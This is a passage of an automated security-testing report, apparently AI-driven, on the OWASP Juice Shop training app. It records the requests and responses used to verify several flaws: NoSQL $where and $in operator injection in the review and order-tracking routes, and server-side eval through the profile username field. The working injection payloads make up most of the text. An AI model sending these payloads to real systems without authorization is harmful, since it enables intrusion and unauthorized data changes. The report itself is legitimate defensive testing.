**Normal request · step 16** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat baseline
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA","liked":true}]}
```

**Attack · step 17** · `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D556172%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat true predicate
```

```http
GET /rest/products/1 && (556172===556172)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA","liked":true}]}
```

**Attack · step 18** · `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D558799%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat false predicate
```

```http
GET /rest/products/1 && (556172===558799)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 19** · `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D556172%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat second true predicate pair
```

```http
GET /rest/products/1 && (558799!==556172)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA","liked":true}]}
```

**Control · step 20** · `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D558799%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat second false predicate pair
```

```http
GET /rest/products/1 && (558799!==558799)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 16 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 200, 5198 B · 200, 395 B · 200, 30 B

the agent said: "id is concatenated unescaped into a $where JS predicate; a true sub-predicate ANDed with the baseline keeps matching product 1 reviews, a false one suppresses them."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-033-2daf02f0b4f0df7b-exchanges.json`, `evidence/T-033-2daf02f0b4f0df7b-poc.har`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟠 High → 🔴 Critical** | CWE-943 · injection | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

Cross-run key `routes/showproductreviews.ts|CWE-943`

<a id="t-034"></a>
#### 🟨 T-034 · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | clear | 2026-12-21 18:31 UTC | [F-034](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-034) |

**Why not confirmed:** No proof: the test ran, but the selected observation reflects the test input.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| **5** | `GET /rest/track-order/vrff5cfd07c` | anonymous | 200, 55 bytes |
| **6** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D842311%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **7** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D847150%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **8** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D842311%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **9** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D847150%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **10** | `GET /rest/track-order/vrff5cfd07c` | anonymous | 200, 55 bytes |
| **11** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D842311%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **12** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D847150%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **13** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D842311%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| **14** | `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D847150%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 5** (baseline input) · `GET /rest/track-order/vrff5cfd07c` as anonymous → 200, 55 bytes

```http
GET /rest/track-order/vrff5cfd07c HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c"}]}
```

**Normal request · step 10** (baseline input) · `GET /rest/track-order/vrff5cfd07c` as anonymous → 200, 55 bytes

```http
GET /rest/track-order/vrff5cfd07c HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c"}]}
```

**Attack · step 6** (true condition) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D842311%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the false condition in step 7: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition's answer; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D842311%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (842311===842311) && 'a'=='a"}]}
```

**Attack · step 7** (false condition) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D847150%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D847150%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (842311===847150) && 'a'=='a"}]}
```

**Attack · step 8** (true condition, second form) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D842311%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the false condition, second form in step 9: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition, second form's answer; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D842311%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (847150!==842311) && 'a'=='a"}]}
```

**Attack · step 9** (false condition, second form) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D847150%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D847150%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (847150!==847150) && 'a'=='a"}]}
```

**Attack · step 11** (true condition) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D842311%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the false condition in step 12: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition's answer; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D842311%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (842311===842311) && 'a'=='a"}]}
```

**Attack · step 12** (false condition) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D847150%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28842311%3D%3D%3D847150%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (842311===847150) && 'a'=='a"}]}
```

**Attack · step 13** (true condition, second form) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D842311%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the false condition, second form in step 14: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition, second form's answer; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D842311%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (847150!==842311) && 'a'=='a"}]}
```

**Attack · step 14** (false condition, second form) · `GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D847150%29%20%26%26%20%2…` as anonymous → 200, 88 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/vrff5cfd07c%27%20%26%26%20%28847150%21%3D%3D847150%29%20%26%26%20%27a%27%3D%3D%27a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrff5cfd07c' && (847150!==847150) && 'a'=='a"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 11 HTTP responses, including responses to true and false conditions.
- **Result** — the selected observation reflects the test input.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the selected observation reflects the test input.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   vrff5cfd07c' && {{predicate}} && 'a'=='a
Responses  baseline 200, 55 B; crafted 200, 88 B

the agent said: "The id parameter is concatenated unsanitized into a MongoDB $where JS predicate, allowing injection that alters which orders are returned."

experiment check: the selected observation reflects the test input
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-poc.har`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png` · [test details](#details-t-034)

<a id="t-062"></a>
#### 🟨 T-062 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-21 18:32 UTC | [F-062](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-062) |

**Why not confirmed:** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 7 | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| 10 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 11 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 12 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 13 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 14 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 15 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 16 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 17 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 18 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 19 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 20 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 21 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 22 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| … | 27 more in the HAR file | | |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 42 HTTP responses, including responses to true and false conditions.
- **Result** — the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation.
- **Verdict** — 🟡 **Undecided.** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  baseline 200, 41 B · 200, 369 B · 200, 290 B · 200, 360 B · 200, 281 B; crafted 500 · 200, 41 B · 200, 369 B · 200, 281 B · 200, 360 B

the agent said: "An $in operator naming a real review id belonging to another author (admin) causes the message overwrite to apply to it despite account-1 not owning it, while a nonexistent id does not match and leaves it unchanged."

experiment check: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-062-f8293d146db101eb-poc.har`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png` · [test details](#details-t-062)

<a id="t-081"></a>
#### 🟨 T-081 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-21 18:35 UTC | [F-081](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | account-1 | 200, 360 bytes |
| **5** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **6** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **8** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **12** | `POST /rest/products/reviews` | account-1 | 200, 298 bytes |
| **13** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| **18** | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| **19** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-081-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 18** (baseline input) · `POST /rest/products/reviews` as account-1 → 200, 476 bytes

```text
the selected text in the answer: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦marker⟧":"vrff28857d8","id":⟦"TQnDiW2MaZxyAAexA"}⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"modified":1,"original":[{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA"}],"updated":[{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"TQnDiW2MaZxyAAexA"}]}
```

**Attack · step 19** (true condition) · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```text
the selected text in the answer: no
Compared with the normal request in step 18: status 403 instead of 200; 13 of 13 JSON values differ, e.g. /modified: 1 → absent; /original/0/message: "Great! We'll have an apple party. Everyone brings an apple  → absent.
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦marker⟧":"vrff28857d8","id":⟦{⟧"$in":["⟦TQnDiW2MaZxyAAexA⟧"]}}

HTTP/1.1 403 Forbidden
content-type: application/json; charset=utf-8

{"error":"Not allowed"}
```

**Step 5** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦(vrff28857d8b70e50f8⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 6** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦vrff28857d8b70e50f8⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 7** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦(vrff28857d8b70e50f8⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 8** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦vrff28857d8b70e50f8⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 12** · `POST /rest/products/reviews` as account-1 → 200, 298 bytes

```text
the selected text in the answer: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦marker⟧":"vrff28857d8","id":⟦"jT23xxCyamgmeFSBZ"}⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"modified":1,"original":[{"message":"vrf58112eee","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ"}],"updated":[{"message":"vrf58112eee","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"jT23xxCyamgmeFSBZ"}]}
```

**Step 13** · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```text
the selected text in the answer: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦marker⟧":"vrff28857d8","id":⟦{⟧"$in":["⟦jT23xxCyamgmeFSBZ⟧"]}}

HTTP/1.1 403 Forbidden
content-type: application/json; charset=utf-8

{"error":"Not allowed"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 9 HTTP responses, including responses to syntax-breaking and balanced inputs. Request entries without a recorded response: 1.
- **Result** — the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 298 B · 200, 476 B; crafted 400 · 404 · 403, 23 B

the agent said: "req.body.id passed unsanitized into findOne/update filters; using {"$in":[id]} on a review account-1 has not yet liked should succeed (200) like a direct id, while a nonexistent id fails (404), showing operator objects are evaluated as filters."

experiment check: the controls stopped at step 19, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-081-poc.har`, `evidence/T-081-nosql-operator-injection-http-1.png` · [test details](#details-t-081)

### Code injection

<a id="t-008"></a>
#### 🟥 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-21 18:36 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 39, 49: 302; baseline input, read with /profile, steps 40, 50: 200; true condition, steps 41, 45, 51, 55: 302, the same answer; true condition, read with /profile, steps 42, 46, 52, 56: its result returned; false condition, steps 43, 47, 53, 57: 302, the same answer; false condition, read with /profile, steps 44, 48, 54, 58: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5112 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5110 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5112 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5110 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5115 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5113 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 500, 1044 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 49, 50, 51, 52, 53, 54, 55, 56, 57, 58.

```text
Test agent's account: Attacker sets username to a #{...} JavaScript expression via POST /profile (carrying marker vrfc2a477f7). GET /profile then evaluates it server-side with eval() and renders the computed result in place of the username, proving arbitrary code execution rather than template reflection.
```

**Normal request · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set plain username
```

```http
POST /profile HTTP/1.1

marker=vrfc2a477f7&username=plainuser

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 40** · `GET /profile` as account-1 → 200, 5108 bytes

```text
Test agent: Baseline profile page shows no evaluated number
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{6184*5279} (true/multiply expression)
```

```http
POST /profile HTTP/1.1

marker=vrfc2a477f7&username=#{6184*5279}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 42** · `GET /profile` as account-1 → 200, 5109 bytes

```text
Test agent: Profile page renders evaluated product 32645336 where username should be
Verifier's observation: its result returned
⟦32645336⟧: result of eval(6184*5279) rendered server-side
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦32645336⟧</p>
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{6184+5279} (false/add expression)
```

```http
POST /profile HTTP/1.1

marker=vrfc2a477f7&username=#{6184+5279}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 44** · `GET /profile` as account-1 → 200, 5106 bytes

```text
Test agent: Profile page renders evaluated sum 11463, distinct from multiply result
Verifier's observation: its result returned
⟦11463⟧: result of eval(6184+5279) rendered server-side
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11463⟧</p>
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second multiply pair #{6184*5280}
```

```http
POST /profile HTTP/1.1

marker=vrfc2a477f7&username=#{6184*5280}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5109 bytes

```text
Test agent: Profile page renders evaluated product 32651520
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">32651520</p>
```

**Attack · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second add pair #{6184+5280}
```

```http
POST /profile HTTP/1.1

marker=vrfc2a477f7&username=#{6184+5280}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 48** · `GET /profile` as account-1 → 200, 5106 bytes

```text
Test agent: Profile page renders evaluated sum 11464
Verifier's observation: its result returned
⟦11464⟧: result of eval(6184+5280) rendered server-side
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11464⟧</p>
```

**Normal request · step 49** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦marker=vrfc2a477f7⟧&username=⟦plainuser⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 50** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5108 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

